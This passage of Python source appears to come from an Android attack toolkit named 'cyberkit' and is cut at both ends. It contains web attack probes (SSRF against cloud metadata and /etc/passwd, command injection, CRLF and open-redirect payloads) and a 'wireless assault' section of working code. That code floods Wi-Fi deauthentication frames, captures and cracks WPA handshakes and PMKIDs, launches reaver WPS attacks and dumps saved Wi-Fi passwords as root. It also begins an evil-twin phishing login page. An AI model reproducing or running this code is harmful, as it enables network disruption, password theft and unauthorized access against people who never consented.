        for res in ex.map(check, hosts):
            if res:
                emit("UP %-15s %s" % res, "ok")
    emit("done", "info")

def t_subenum(cfg, emit):
    domain = cfg.get("domain", "").strip()
    wl_path = cfg.get("wordlist", "").strip()
    words = SUBDOMAINS
    if wl_path and os.path.isfile(wl_path):
        with open(wl_path, "r", errors="ignore") as f:
            words = [w.strip() for w in f if w.strip()]
    emit("enumerating subdomains of %s (%d words)" % (domain, len(words)), "info")
    found = 0
    def probe(w):
        host = "%s.%s" % (w, domain)
        try:
            return host, socket.gethostbyname(host)
        except Exception:
            return None
    with concurrent.futures.ThreadPoolExecutor(max_workers=100) as ex:
        for res in ex.map(probe, words):
            if res:
                found += 1
                emit("%-45s %s" % (res[0], res[1]), "ok")
    emit("done. %d subdomains resolved" % found, "info")

def t_dns(cfg, emit):
    domain = cfg.get("domain", "").strip()
    rtype = (cfg.get("type", "A") or "A").upper()
    emit("query %s %s" % (domain, rtype), "info")
    try:
        answers = dns_query(domain, rtype)
    except Exception as e:
        emit("query failed: %s" % e, "err"); return
    if not answers:
        emit("no records", "err"); return
    for rtype_out, val in answers:
        emit("%-6s %s" % (rtype_out, val), "ok")

def t_wifi(cfg, emit):
    emit("wifi recon (android shell)", "info")
    try:
        out = subprocess.run(["cmd", "wifi", "list-scan-results"], capture_output=True, text=True, timeout=15)
        text = out.stdout or out.stderr
    except Exception as e:
        emit("scan failed: %s" % e, "err"); return
    if not text.strip():
        emit("no results (su -c 'cmd wifi start-scan')", "err"); return
    for line in text.splitlines():
        emit(line.rstrip(), "out")


# --------------------------------------------------------------------------------------
# extended web modules
# --------------------------------------------------------------------------------------
def _norm(url):
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    return url

WAF_SIGNATURES = {
    "cloudflare": ["cf-ray", "__cfduid", "cloudflare"],
    "akamai": ["akamai", "ak-bmsc", "akamai-grn"],
    "sucuri": ["sucuri", "x-sucuri-id"],
    "incapsula/imperva": ["incap_ses", "visid_incap", "x-iinfo"],
    "f5 big-ip": ["bigipserver", "x-wa-info"],
    "aws alb/waf": ["awselb", "x-amzn-requestid", "x-amzn-trace-id"],
    "barracuda": ["barra_counter_session", "barracuda"],
    "modsecurity": ["mod_security", "modsecurity", "security rules"],
    "wordfence": ["wordfence"],
    "fastly": ["x-fastly", "fastly"],
}

def t_waf(cfg, emit):
    url = _norm(cfg.get("url", "").strip())
    emit("waf detect %s" % url, "info")
    st0, h0, b0, f0 = http_req(url)
    if st0 is None:
        emit("baseline failed: %s" % f0, "err"); return
    attack = url + urllib.parse.quote("' OR 1=1-- <script>alert(1)</script> ../../etc/passwd")
    st1, h1, b1, f1 = http_req(attack)
    blob = " ".join("%s:%s" % (k.lower(), v) for k, v in list(h0.items()) + list(h1.items())).lower()
    blob += " " + b0[:4000].decode("utf-8", "replace").lower()
    found = []
    for waf, sigs in WAF_SIGNATURES.items():
        if any(sig in blob for sig in sigs):
            found.append(waf)
    if found:
        for w in found:
            emit("[WAF] %s" % w, "ok")
    else:
        emit("no known WAF signature", "out")
    if st1 in (403, 406, 429, 501):
        emit("[WAF] attack request blocked with %s" % st1, "ok")
    else:
        emit("attack request status %s - not obviously blocked" % st1, "out")

def t_techfp(cfg, emit):
    url = _norm(cfg.get("url", "").strip())
    st, h, b, f = http_req(url)
    if st is None:
        emit("failed: %s" % f, "err"); return
    hh = {k.lower(): v for k, v in h.items()}
    blob = (b[:20000].decode("utf-8", "replace") + " " + " ".join("%s=%s" % i for i in hh.items())).lower()
    sigs = {
        "WordPress": ["wp-content", "wp-includes", "wordpress"],
        "Drupal": ["drupal", "sites/default/files"],
        "Joomla": ["joomla", "/components/com_"],
        "Magento": ["magento", "mage/cookies"],
        "Shopify": ["shopify", "cdn.shopify"],
        "Django": ["csrftoken", "django"],
        "Laravel": ["laravel_session", "laravel"],
        "Ruby on Rails": ["csrf-token", "ruby on rails"],
        "ASP.NET": ["asp.net", "__viewstate", "x-aspnet"],
        "PHP": ["phpsessid", "x-powered-by: php"],
        "nginx": ["server: nginx"],
        "Apache": ["server: apache"],
        "React": ["react", "data-reactroot", "_next/static"],
        "Angular": ["ng-version", "angular"],
        "Vue": ["vue.js", "__vue__"],
        "Cloudflare": ["cf-ray", "cloudflare"],
        "Bootstrap": ["bootstrap.min.css", "bootstrap.js"],
        "jQuery": ["jquery"],
        "Google Analytics": ["gtag(", "google-analytics"],
    }
    hits = [name for name, sigs2 in sigs.items() if any(x in blob for x in sigs2)]
    if hits:
        for x in hits:
            emit("[TECH] %s" % x, "ok")
    else:
        emit("no signatures matched", "out")
    for k in ("server", "x-powered-by", "x-generator"):
        if k in hh:
            emit("%s: %s" % (k, hh[k]), "info")

def t_redirect(cfg, emit):
    url = _norm(cfg.get("url", "").strip())
    emit("open redirect probe %s" % url, "info")
    payloads = ["https://evil.example.com", "//evil.example.com", "/\\evil.example.com",
                "https:evil.example.com", "////evil.example.com"]
    base_host = urllib.parse.urlparse(url).netloc
    for p in payloads:
        target = url + urllib.parse.quote(p)
        st, h, b, final = http_req(target, redirects=True)
        fh = urllib.parse.urlparse(final).netloc if final else ""
        if fh and fh != base_host:
            emit("[HIT] -> %s  (payload %r)" % (final, p), "ok")
        else:
            emit("[--] %r stays on %s" % (p, fh or "?"), "out")

def t_ssrf(cfg, emit):
    url = _norm(cfg.get("url", "").strip())
    emit("ssrf probe %s" % url, "info")
    payloads = ["http://127.0.0.1:80/", "http://169.254.169.254/latest/meta-data/",
                "http://localhost:22/", "file:///etc/passwd", "http://[::1]/"]
    markers = ["root:x:0:0", "ami-id", "instance-id", "SSH-", "127.0.0.1"]
    for p in payloads:
        target = url + urllib.parse.quote(p, safe="")
        st, h, b, final = http_req(target, timeout=8)
        text = b.decode("utf-8", "replace") if b else ""
        hit = [m for m in markers if m in text]
        if hit:
            emit("[HIT] %r -> marker %s" % (p, hit), "ok")
        else:
            emit("[--] %r status %s (%d bytes)" % (p, st, len(text)), "out")

def t_crlf(cfg, emit):
    url = _norm(cfg.get("url", "").strip())
    emit("crlf injection probe %s" % url, "info")
    payloads = ["%0d%0aX-Injected:cyberkit", "%0aX-Injected:cyberkit",
                "%E5%98%8A%E5%98%8DX-Injected:cyberkit", "\r\nX-Injected: cyberkit"]
    for p in payloads:
        target = url + p
        st, h, b, final = http_req(target, timeout=8)
        hh = {k.lower(): v for k, v in h.items()}
        if "x-injected" in hh:
            emit("[HIT] header injected via %r -> %s" % (p, hh["x-injected"]), "ok")
        else:
            emit("[--] %r no inject (status %s)" % (p, st), "out")

def t_cmdi(cfg, emit):
    url = _norm(cfg.get("url", "").strip())
    emit("command injection (time-based) %s" % url, "info")
    t0 = time.time(); http_req(url + urllib.parse.quote("1")); base = time.time() - t0
    emit("baseline %.2fs" % base, "out")
    for p in [";sleep 5", "|sleep 5", "`sleep 5`", "$(sleep 5)", "&& sleep 5"]:
        target = url + urllib.parse.quote(p)
        t0 = time.time()
        try:
            http_req(target, timeout=12)
        except Exception:
            pass
        dt = time.time() - t0
        if dt - base >= 4:
            emit("[HIT] %r -> %.2fs delay" % (p, dt), "ok")
        else:
            emit("[--] %r -> %.2fs" % (p, dt), "out")

def t_cors(cfg, emit):
    url = _norm(cfg.get("url", "").strip())
    emit("cors misconfig probe %s" % url, "info")
    for origin in ("https://evil.example.com", "null"):
        st, h, b, f = http_req(url, headers={"Origin": origin})
        hh = {k.lower(): v for k, v in h.items()}
        acao = hh.get("access-control-allow-origin", "")
        acac = hh.get("access-control-allow-credentials", "")
        if acao == "*":
            emit("[WARN] ACAO wildcard with Origin %s" % origin, "err")
        elif acao == origin or acao == "null":
            tag = "ok" if acac.lower() == "true" else "info"
            emit("[HIT] reflects Origin %s (credentials=%s)" % (origin, acac or "no"), tag)
        else:
            emit("[--] Origin %s -> ACAO %r" % (origin, acao), "out")

def t_cookies(cfg, emit):
    url = _norm(cfg.get("url", "").strip())
    st, h, b, f = http_req(url)
    if st is None:
        emit("failed: %s" % f, "err"); return
    raw = h.get("Set-Cookie") or h.get("set-cookie")
    if not raw:
        emit("no Set-Cookie header", "out"); return
    emit("Set-Cookie: %s" % raw, "info")
    low = raw.lower()
    if "httponly" not in low:
        emit("[WARN] missing HttpOnly (XSS can steal it)", "err")
    if "secure" not in low:
        emit("[WARN] missing Secure (sent over http)", "err")
    if "samesite" not in low:
        emit("[WARN] missing SameSite (CSRF exposure)", "err")
    else:
        m = re.search(r"samesite=([a-z]+)", low)
        if m:
            emit("SameSite=%s" % m.group(1), "info")

def t_graphql(cfg, emit):
    url = _norm(cfg.get("url", "").strip())
    emit("graphql introspection %s" % url, "info")
    q = '{"query":"{__schema{types{name}}}"}'
    st, h, b, f = http_req(url, method="POST", data=q.encode(),
                          headers={"Content-Type": "application/json"})
    text = b.decode("utf-8", "replace") if b else ""
    if st is None:
        emit("failed: %s" % f, "err"); return
    if "__schema" in text:
        try:
            data = json.loads(text)
            types = data.get("data", {}).get("__schema", {}).get("types", [])
            emit("[INTROSPECTION ENABLED] %d types" % len(types), "ok")
            for t in types[:40]:
                emit("  " + t.get("name", "?"), "out")
        except Exception:
            emit("[INTROSPECTION] enabled (raw match)", "ok")
    else:
        emit("no introspection (status %s)" % st, "out")

def t_jsapi(cfg, emit):
    url = _norm(cfg.get("url", "").strip())
    emit("js endpoint harvest %s" % url, "info")
    st, h, b, f = http_req(url)
    if st is None:
        emit("failed: %s" % f, "err"); return
    html = b.decode("utf-8", "replace")
    srcs = re.findall(r'<script[^>]+src=["\']([^"\']+)["\']', html)
    paths = set()
    for src in srcs[:15]:
        full = urllib.parse.urljoin(url, src)
        _, _, js, _ = http_req(full)
        t = js.decode("utf-8", "replace") if js else ""
        for m in re.findall(r'["\'](/[a-zA-Z0-9_\-/]{2,60})["\']', t):
            paths.add(m)
        for m in re.findall(r'(https?://[a-zA-Z0-9_\-./]+)', t):
            paths.add(m)
        emit("script: %s" % full, "out")
    if paths:
        for p in sorted(paths)[:80]:
            emit("  %s" % p, "ok")
    else:
        emit("no endpoints found", "err")
    emit("harvested %d unique paths" % len(paths), "info")

def t_emailsec(cfg, emit):
    domain = cfg.get("domain", "").strip()
    emit("email security posture %s" % domain, "info")
    try:
        txts = [v for t, v in dns_query(domain, "TXT") if t == "TXT"]
    except Exception as e:
        emit("txt lookup failed: %s" % e, "err"); txts = []
    spf = [t for t in txts if t.startswith("v=spf1")]
    if spf:
        emit("[OK] SPF: %s" % spf[0], "ok")
        if "-all" not in spf[0]:
            emit("[WARN] SPF not hard-fail (-all missing)", "err")
    else:
        emit("[WARN] no SPF record", "err")
    try:
        dmarc = [v for t, v in dns_query("_dmarc." + domain, "TXT") if t == "TXT"]
    except Exception:
        dmarc = []
    if dmarc:
        emit("[OK] DMARC: %s" % dmarc[0], "ok")
        if "p=none" in dmarc[0] or "p=none" in dmarc[0].lower():
            emit("[WARN] DMARC policy none (monitor only)", "info")
    else:
        emit("[WARN] no DMARC record", "err")

def t_robots(cfg, emit):
    url = _norm(cfg.get("url", "").strip()).rstrip("/")
    for path in ("/robots.txt", "/sitemap.xml", "/.well-known/security.txt"):
        st, h, b, f = http_req(url + path)
        if st == 200 and b:
            emit("[%s] %d bytes" % (path, len(b)), "ok")
            for line in b.decode("utf-8", "replace").splitlines()[:40]:
                emit("  " + line.rstrip(), "out")
        else:
            emit("[--] %s -> %s" % (path, st), "out")

def t_tlsscan(cfg, emit):
    host = cfg.get("host", "").strip()
    import warnings
    warnings.filterwarnings("ignore", category=DeprecationWarning)
    emit("tls version scan %s:443" % host, "info")
    for label, proto in [("TLS1.0", ssl.TLSVersion.TLSv1), ("TLS1.1", ssl.TLSVersion.TLSv1_1),
                         ("TLS1.2", ssl.TLSVersion.TLSv1_2), ("TLS1.3", ssl.TLSVersion.TLSv1_3)]:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        try:
            ctx.minimum_version = proto
            ctx.maximum_version = proto
        except Exception:
            continue
        try:
            with socket.create_connection((host, 443), timeout=6) as raw:
                with ctx.wrap_socket(raw, server_hostname=host):
                    tag = "ok"
                    if label in ("TLS1.0", "TLS1.1"):
                        tag = "err"
                    emit("[%s] supported" % label, tag)
        except Exception:
            emit("[%s] not supported" % label, "out")

def t_fullscan(cfg, emit):
    url = _norm(cfg.get("url", "").strip())
    emit("=== FULL SCAN %s ===" % url, "info")
    for name, fn, arg in [("headers", t_headers_audit, "url"), ("tech", t_techfp, "url"),
                          ("waf", t_waf, "url"), ("cors", t_cors, "url"),
                          ("cookies", t_cookies, "url"), ("robots", t_robots, "url"),
                          ("redirect", t_redirect, "url")]:
        emit("--- %s ---" % name, "info")
        try:
            fn({arg: url}, emit)
        except Exception as e:
            emit("%s failed: %r" % (name, e), "err")
    emit("=== FULL SCAN COMPLETE ===", "info")

def t_loadtest(cfg, emit):
    url = _norm(cfg.get("url", "").strip())
    threads = max(1, min(50, int(cfg.get("threads", "20") or 20)))
    duration = max(1, min(30, int(cfg.get("seconds", "10") or 10)))
    host = urllib.parse.urlparse(url).hostname or ""
    try:
        ip = ipaddress.ip_address(socket.gethostbyname(host))
    except Exception as e:
        emit("resolve failed: %s" % e, "err"); return
    if not (ip.is_loopback or ip.is_private):
        emit("refused: load testing is limited to loopback/private lab hosts", "err"); return
    emit("load test %s for %ds, %d workers (own-host only)" % (url, duration, threads), "info")
    stop = time.time() + duration
    counts = {"ok": 0, "err": 0}
    lat = []
    lock = threading.Lock()
    def worker():
        while time.time() < stop:
            t0 = time.time()
            st, h, b, f = http_req(url, timeout=5)
            dt = time.time() - t0
            with lock:
                lat.append(dt)
                if st and st < 500:
                    counts["ok"] += 1
                else:
                    counts["err"] += 1
    ws = [threading.Thread(target=worker) for _ in range(threads)]
    for w in ws: w.start()
    for w in ws: w.join()
    total = counts["ok"] + counts["err"]
    if lat:
        lat.sort()
        p95 = lat[int(len(lat) * 0.95) - 1] if len(lat) > 1 else lat[0]
        emit("requests: %d  ok: %d  err: %d" % (total, counts["ok"], counts["err"]), "ok")
        emit("rps: %.1f  avg: %.1fms  p95: %.1fms" % (total / duration, (sum(lat) / len(lat)) * 1000, p95 * 1000), "ok")


# --------------------------------------------------------------------------------------
# v3 — wireless, mitm and assault modules
# --------------------------------------------------------------------------------------
_ROOT = None

def _run_sh(cmd, timeout=20, root=False):
    argv = ["su", "-c", cmd] if root else ["sh", "-c", cmd]
    try:
        r = subprocess.run(argv, capture_output=True, text=True, timeout=timeout)
        return r.returncode, (r.stdout or "").strip(), (r.stderr or "").strip()
    except FileNotFoundError:
        return 127, "", "command not found"
    except subprocess.TimeoutExpired:
        return 124, "", "timeout"

def _is_root():
    global _ROOT
    if _ROOT is None:
        if hasattr(os, "geteuid") and os.geteuid() == 0:
            _ROOT = True
        else:
            rc, out, _ = _run_sh("id -u", timeout=5, root=True)
            _ROOT = rc == 0 and out.strip().endswith("0")
    return _ROOT


def _root_delegate(key, cfg, emit):
    """re-run this tool through su so raw sockets / monitor mode are available."""
    if os.environ.get("CYBERKIT_RAW") == "1":
        return False
    if hasattr(os, "geteuid") and os.geteuid() == 0:
        return False
    if not _is_root():
        return False
    args = [sys.executable, os.path.abspath(__file__), key]
    args += ["%s=%s" % (k, v) for k, v in cfg.items()]
    cmd = " ".join(shlex.quote(a) for a in args)
    emit("escalating via su ...", "info")
    try:
        # su resets HOME to / on Android, which would move the state files
        # (acl.json, the omni database, the model cache) to the wrong place.
        run_env = dict(os.environ, CYBERKIT_RAW="1")
        # su resets HOME to "/", so carry the real home in a variable it keeps
        run_env["CYBERKIT_HOME"] = _AI_HOME
        run_env["HOME"] = _AI_HOME
        run_env["CYBERKIT_UID"] = str(os.getuid())
        run_env["USER"] = run_env.get("USER") or os.environ.get("LOGNAME") or "operator"
        proc = subprocess.Popen(["su", "-c", cmd], stdout=subprocess.PIPE,
                                stderr=subprocess.STDOUT, text=True, bufsize=1,
                                env=run_env)
    except Exception as e:
        emit("su launch failed: %s" % e, "err")
        return False
    try:
        for line in proc.stdout:
            line = line.rstrip()
            if not line:
                continue
            tag = "ok" if line.startswith("[+]") else ("err" if line.startswith("[!]") else "out")
            emit(re.sub(r"^\[[+!]\]\s*", "", line), tag)
    finally:
        proc.wait()
    return True

def _need_root(key, cfg, emit):
    if hasattr(os, "geteuid") and os.geteuid() == 0:
        return True
    if _root_delegate(key, cfg, emit):
        return False
    emit("root required (su unavailable)", "err")
    return False

def _have(binary):
    return shutil.which(binary) is not None

def _intval(cfg, key, default, lo, hi):
    try:
        v = int(str(cfg.get(key, default)).strip() or default)
    except Exception:
        v = default
    return max(lo, min(hi, v))

def _wifi_iface():
    rc, out, _ = _run_sh("ip -o link 2>/dev/null || ls /sys/class/net")
    for tok in re.findall(r"(\w+)", out or ""):
        if tok.startswith("wlan") or tok.startswith("wifi"):
            return tok
    return "wlan0"

def _my_mac(iface):
    try:
        with open("/sys/class/net/%s/address" % iface) as f:
            return f.read().strip().lower()
    except Exception:
        return None

def _mac(s):
    s = s.strip().lower().replace("-", ":")
    parts = s.split(":")
    if len(parts) != 6:
        raise ValueError("bad mac: %s" % s)
    return bytes(int(x, 16) for x in parts)

def _bssid_variants(bssid):
    b = bssid.strip().lower()
    if b in ("ff:ff:ff:ff:ff:ff", "all", "broadcast", ""):
        return ["ff:ff:ff:ff:ff:ff"]
    return [b]

def _monitor_iface(iface, emit):
    rc, out, _ = _run_sh("iw dev %s info" % iface)
    if "type monitor" in out:
        return iface
    mon = "mon0"
    _run_sh("iw dev %s interface add %s type monitor" % (iface, mon), root=True)
    _run_sh("ip link set %s up" % mon, root=True)
    rc, out, _ = _run_sh("iw dev %s info" % mon)
    if "type monitor" in out:
        emit("monitor interface %s up" % mon, "ok")
        return mon
    emit("monitor mode unavailable (root + driver support required)", "err")
    return None

def _raw_socket(iface):
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003))
    s.bind((iface, 0))
    s.settimeout(1.0)
    return s

def _radiotap():
    return b"\x00\x00\x08\x00" + b"\x00\x00\x00\x00"

def _deauth_frame(bssid, client, reason=7):
    fc = b"\xc0\x00" + b"\x00\x00"
    return (_radiotap() + fc + _mac(client) + _mac(bssid) + _mac(bssid)
            + b"\x00\x00" + struct.pack("<H", reason))

def t_wifiatk(cfg, emit):
    if not _need_root("wifiatk", cfg, emit):
        return
    iface = cfg.get("iface", "").strip() or _wifi_iface()
    bssid = cfg.get("bssid", "").strip()
    count = _intval(cfg, "count", 2000, 10, 200000)
    mode = (cfg.get("mode", "sweep") or "sweep").strip().lower()
    emit("wifi assault: iface=%s mode=%s count=%d" % (iface, mode, count), "info")
    mon = _monitor_iface(iface, emit)
    if not mon:
        return
    try:
        raw = _raw_socket(mon)
    except Exception as e:
        emit("raw socket failed: %s" % e, "err")
        return
    frames = 0
    try:
        for target in _bssid_variants(bssid):
            try:
                client = "ff:ff:ff:ff:ff:ff" if mode != "target" else target
                frame = _deauth_frame(target if mode != "client" else bssid, client)
            except ValueError as e:
                emit(str(e), "err")
                return
            for i in range(count):
                try:
                    raw.send(frame)
                    frames += 1
                except Exception as e:
                    emit("send failed: %s" % e, "err")
                    break
                if frames % 100 == 0:
                    emit("injected %d deauth frames -> %s" % (frames, target), "ok")
    finally:
        raw.close()
    emit("assault complete. %d frames injected" % frames, "ok")

def _eapol_frame(pkt, linktype):
    if linktype == 127:
        if len(pkt) < 4:
            return None
        rtlen = pkt[2] | (pkt[3] << 8)
        frame = pkt[rtlen:]
    elif linktype == 105:
        frame = pkt
    else:
        return None
    if len(frame) < 30:
        return None
    fc0 = frame[0]
    if (fc0 >> 2) & 3 != 2:
        return None
    idx = frame.find(b"\x88\x8e")
    if idx < 0:
        return None
    body = frame[idx + 2:]
    return dict(body=body, a1=frame[4:10], a2=frame[10:16], a3=frame[16:22])

def _parse_eapol(body):
    if len(body) < 99:
        return None
    version, ptype, plen = struct.unpack("!BBH", body[:4])
    if ptype != 3:
        return None
    d = body[4:]
    key_info = struct.unpack("!H", d[1:3])[0]
    kdl = struct.unpack("!H", d[93:95])[0]
    return dict(info=key_info, nonce=d[13:45], mic=d[77:93],
                key_data=d[95:95 + kdl], raw=body)

def _pcap_frames(path):
    with open(path, "rb") as f:
        data = f.read()
    if len(data) < 24:
        return 0, []
    magic = data[:4]
    if magic in (b"\xd4\xc3\xb2\xa1", b"\x4d\x3c\xb2\xa1"):
        endian = "<"
    elif magic in (b"\xa1\xb2\xc3\xd4", b"\xa1\xb2\x3c\x4d"):
        endian = ">"
    else:
        return 0, []
    linktype = struct.unpack(endian + "I", data[20:24])[0]
    off, out = 24, []
    while off + 16 <= len(data):
        ts_s, ts_u, incl, orig = struct.unpack(endian + "IIII", data[off:off + 16])
        off += 16
        out.append(data[off:off + incl])
        off += incl
    return linktype, out

def _prf512(key, a, b):
    out = b""
    i = 0
    while len(out) < 64:
        out += hmac.new(key, a + b + bytes([i]), hashlib.sha1).digest()
        i += 1
    return out[:64]

def _pmkid(pmk, ap, sta):
    return hmac.new(pmk, b"PMK Name" + _mac(ap) + _mac(sta), hashlib.sha1).digest()[:16]

def _kde_pmkid(key_data):
    i = 0
    while i + 2 <= len(key_data):
        iid, ilen = key_data[i], key_data[i + 1]
        if iid == 0xdd and ilen >= 4 and i + 6 + 16 <= len(key_data):
            if key_data[i + 2:i + 5] == b"\x00\x0f\xac" and key_data[i + 5] == 4:
                return key_data[i + 6:i + 6 + 16]
        i += 2 + ilen
    return None

def t_handshake(cfg, emit):
    if not _need_root("handshake", cfg, emit):
        return
    iface = cfg.get("iface", "").strip() or _wifi_iface()
    bssid = cfg.get("bssid", "").strip().lower()
    seconds = _intval(cfg, "seconds", 60, 5, 3600)
    out = cfg.get("output", "").strip() or os.path.expanduser("~/cyberkit/handshake_%s.pcap" % time.strftime("%Y%m%d_%H%M%S"))
    mon = _monitor_iface(iface, emit)
    if not mon:
        return
    try:
        raw = _raw_socket(mon)
    except Exception as e:
        emit("raw socket failed: %s" % e, "err")
        return
    out = os.path.expanduser(out)
    parent = os.path.dirname(out)
    if parent:
        os.makedirs(parent, exist_ok=True)
    stop = time.time() + seconds
    captured = 0
    emit("capturing EAPOL on %s for %ds -> %s" % (mon, seconds, out), "info")
    with open(out, "wb") as f:
        f.write(struct.pack("<IHHiIII", 0xa1b2c3d4, 2, 4, 0, 0, 65535, 127))
        while time.time() < stop:
            try:
                pkt = raw.recv(4096)
            except socket.timeout:
                continue
            except Exception as e:
                emit("sniff error: %s" % e, "err")
                break
            info = _eapol_frame(pkt, 127)
            if not info:
                continue
            if bssid and bssid != "ff:ff:ff:ff:ff:ff":
                try:
                    if _mac(bssid) not in (info["a1"], info["a2"], info["a3"]):
                        continue
                except ValueError:
                    pass
            eap = _parse_eapol(info["body"])
            if not eap:
                continue
            ts = time.time()
            rec = struct.pack("<IIII", int(ts), int((ts % 1) * 1e6), len(pkt), len(pkt)) + pkt
            f.write(rec)
            captured += 1
            info_bits = eap["info"]
            kind = "msg1" if (info_bits & 0x0080 and not info_bits & 0x0100) else \
                   "msg2" if (info_bits & 0x0100 and not info_bits & 0x0080 and not info_bits & 0x0200) else \
                   "msg3" if (info_bits & 0x0100 and info_bits & 0x0080 and info_bits & 0x0200) else \
                   "msg4" if (info_bits & 0x0100 and not info_bits & 0x0080 and info_bits & 0x0200) else "other"
            emit("EAPOL %-5s  replay=%s" % (kind, binascii.hexlify(eap["raw"][5:13]).decode()), "ok")
    raw.close()
    emit("capture done. %d EAPOL frames -> %s" % (captured, out), "ok" if captured else "err")

def t_wpacrack(cfg, emit):
    pcap = cfg.get("pcap", "").strip()
    ssid = cfg.get("ssid", "").strip()
    wordlist = cfg.get("wordlist", "").strip()
    if not pcap or not os.path.exists(pcap):
        emit("pcap not found: %s" % pcap, "err")
        return
    if not ssid:
        emit("ssid required", "err")
        return
    words = DEFAULT_WORDLIST
    if wordlist:
        try:
            with open(os.path.expanduser(wordlist), "r", errors="ignore") as f:
                words = [w.strip() for w in f if w.strip()]
        except Exception as e:
            emit("wordlist error: %s" % e, "err")
            return
    linktype, frames = _pcap_frames(os.path.expanduser(pcap))
    emit("parsing %d frames (linktype %d)" % (len(frames), linktype), "info")
    anonce = snonce = mic = None
    mic_raw = None
    ap = sta = None
    pmkid = None
    for pkt in frames:
        info = _eapol_frame(pkt, linktype)
        if not info:
            continue
        eap = _parse_eapol(info["body"])
        if not eap:
            continue
        bits = eap["info"]
        ack = bool(bits & 0x0080)
        has_mic = bool(bits & 0x0100)
        if ack and not has_mic:
            anonce = eap["nonce"]
            ap, sta = info["a2"], info["a1"]
        elif has_mic and not ack and not (bits & 0x0200):
            snonce = eap["nonce"]
            mic = eap["mic"]
            mic_raw = bytearray(eap["raw"])
            mic_raw[81:97] = b"\x00" * 16
            ap, sta = info["a1"], info["a2"]
        if pmkid is None:
            pmid = _kde_pmkid(eap["key_data"])
            if pmid:
                pmkid = pmid
                if not ap:
                    ap, sta = info["a2"], info["a1"]
    if not pmkid and not (anonce and snonce and mic):
        emit("no usable handshake or PMKID in capture", "err")
        return
    if pmkid and not (ap and sta):
        pmkid = None
    if pmkid:
        emit("PMKID found: %s" % binascii.hexlify(pmkid).decode(), "ok")
    emit("AP=%s STA=%s words=%d" % (
        ":".join("%02x" % b for b in ap) if ap else "?",
        ":".join("%02x" % b for b in sta) if sta else "?", len(words)), "info")
    if ap and sta:
        a_mac = ":".join("%02x" % b for b in ap)
        s_mac = ":".join("%02x" % b for b in sta)
    for i, word in enumerate(words):
        pmk = hashlib.pbkdf2_hmac("sha1", word.encode(), ssid.encode(), 4096, 32)
        hit = False
        if pmkid and not hit:
            hit = _pmkid(pmk, a_mac, s_mac) == pmkid
        if not hit and anonce and snonce and mic:
            a = min(anonce, snonce)
            b = max(anonce, snonce)
            ptk = _prf512(pmk, b"Pairwise key expansion",
                          min(_mac(a_mac), _mac(s_mac)) + max(_mac(a_mac), _mac(s_mac)) + a + b)
            kck = ptk[:16]
            want = hmac.new(kck, bytes(mic_raw), hashlib.sha1).digest()[:16]
            hit = want == mic
        if hit:
            emit("KEY FOUND: %s" % word, "ok")
            return
        if i and i % 500 == 0:
            emit("tested %d/%d" % (i, len(words)), "info")
    emit("key not in wordlist (%d tried)" % len(words), "err")

def _wps_checksum(pin7):
    acc = 0
    for i, c in enumerate(str(pin7)):
        acc += int(c) * (3 if i % 2 == 0 else 1)
    return (10 - acc % 10) % 10

def t_wpspin(cfg, emit):
    bssid = cfg.get("bssid", "").strip().lower().replace("-", ":")
    iface = cfg.get("iface", "").strip() or _wifi_iface()
    try:
        hexs = bssid.replace(":", "")
    except Exception:
        hexs = ""
    if len(hexs) != 12:
        emit("bssid must be aa:bb:cc:dd:ee:ff", "err")
        return
    emit("wps pin forge for %s" % bssid, "info")
    derived = []
    try:
        tail = int(hexs[6:], 16)
        head = int(hexs[:6], 16)
        derived.append(("d-link", tail % 10000000))
        derived.append(("arris", int(hexs[2:], 16) % 10000000))
        derived.append(("generic", int(hexs[4:], 16) % 10000000))
        derived.append(("belkin", int(hexs[6:10], 16) * 10 % 10000000))
        derived.append(("sum", (head + tail) % 10000000))
    except Exception as e:
        emit("derive error: %s" % e, "err")
    seen = set()
    for vendor, pin in derived:
        p = "%07d" % pin
        full = p + str(_wps_checksum(p))
        if full in seen:
            continue
        seen.add(full)
        emit("%-8s pin=%s  checksum=%s" % (vendor, p, full), "ok")
    if _have("reaver"):
        emit("reaver present - launching pin attack", "info")
        rc, out, err = _run_sh("reaver -i %s -b %s -vv" % (iface, bssid), timeout=120, root=True)
        for line in (out + "\n" + err).splitlines():
            if line.strip():
                emit(line.strip(), "out")
    else:
        emit("install reaver for live pin attack", "info")

def t_wifikeys(cfg, emit):
    if not _is_root():
        emit("root required to read wifi stores", "err")
        return
    targets = [
        "/data/misc/apexdata/com.android.wifi/WifiConfigStore.xml",
        "/data/misc/wifi/WifiConfigStore.xml",
        "/data/misc/wifi/wpa_supplicant.conf",
        "/data/misc/wifi/WifiConfigStoreSoftAp.xml",
    ]
    found = 0
    for path in targets:
        rc, out, err = _run_sh("cat %s 2>/dev/null" % path, root=True)
        if rc != 0 or not out:
            continue
        emit("--- %s ---" % path, "info")
        if path.endswith(".xml"):
            for block in re.findall(r"<Network>(.*?)</Network>", out, re.S):
                ss = re.search(r'name="SSID">([^<]*)<', block)
                pk = re.search(r'name="PreSharedKey">([^<]*)<', block)
                if ss:
                    ssid = ss.group(1).replace("&quot;", "").strip('"')
                    key = pk.group(1).replace("&quot;", "").strip('"') if pk else ""
                    emit("%-32s %s" % (ssid, key or "(open / enterprise)"), "ok")
                    found += 1
        else:
            for m in re.finditer(r'network=\{[^}]*ssid="([^"]*)"[^}]*psk="([^"]*)"', out, re.S):
                emit("%-32s %s" % (m.group(1), m.group(2)), "ok")
                found += 1
    emit("networks recovered: %d" % found, "ok" if found else "err")

def t_eviltwin(cfg, emit):
    port = _intval(cfg, "port", 80, 1, 65535)
    ssid = cfg.get("ssid", "Free_WiFi").strip() or "Free_WiFi"
    log = os.path.expanduser("~/cyberkit/captured.txt")
    os.makedirs(os.path.dirname(log), exist_ok=True)
    page = """<!doctype html><html><head><meta name=viewport content="width=device-width,initial-scale=1">
<title>%s</title><style>body{background:#0b1220;color:#cfe;font-family:sans-serif;display:flex;
height:100vh;align-items:center;justify-content:center;margin:0}form{background:#131c30;padding:28px;
border-radius:12px;width:300px}h2{margin:0 0 14px}input{width:100%%;padding:12px;margin:8px 0;
background:#0a1020;border:1px solid #2a3a55;color:#fff;border-radius:8px}button{width:100%%;padding:12px;
margin-top:10px;background:#1e88ff;color:#fff;border:0;border-radius:8px;font-size:15px}</style></head>
<body><form method=post action=/login><h2>%s</h2><p>Sign in to continue</p>
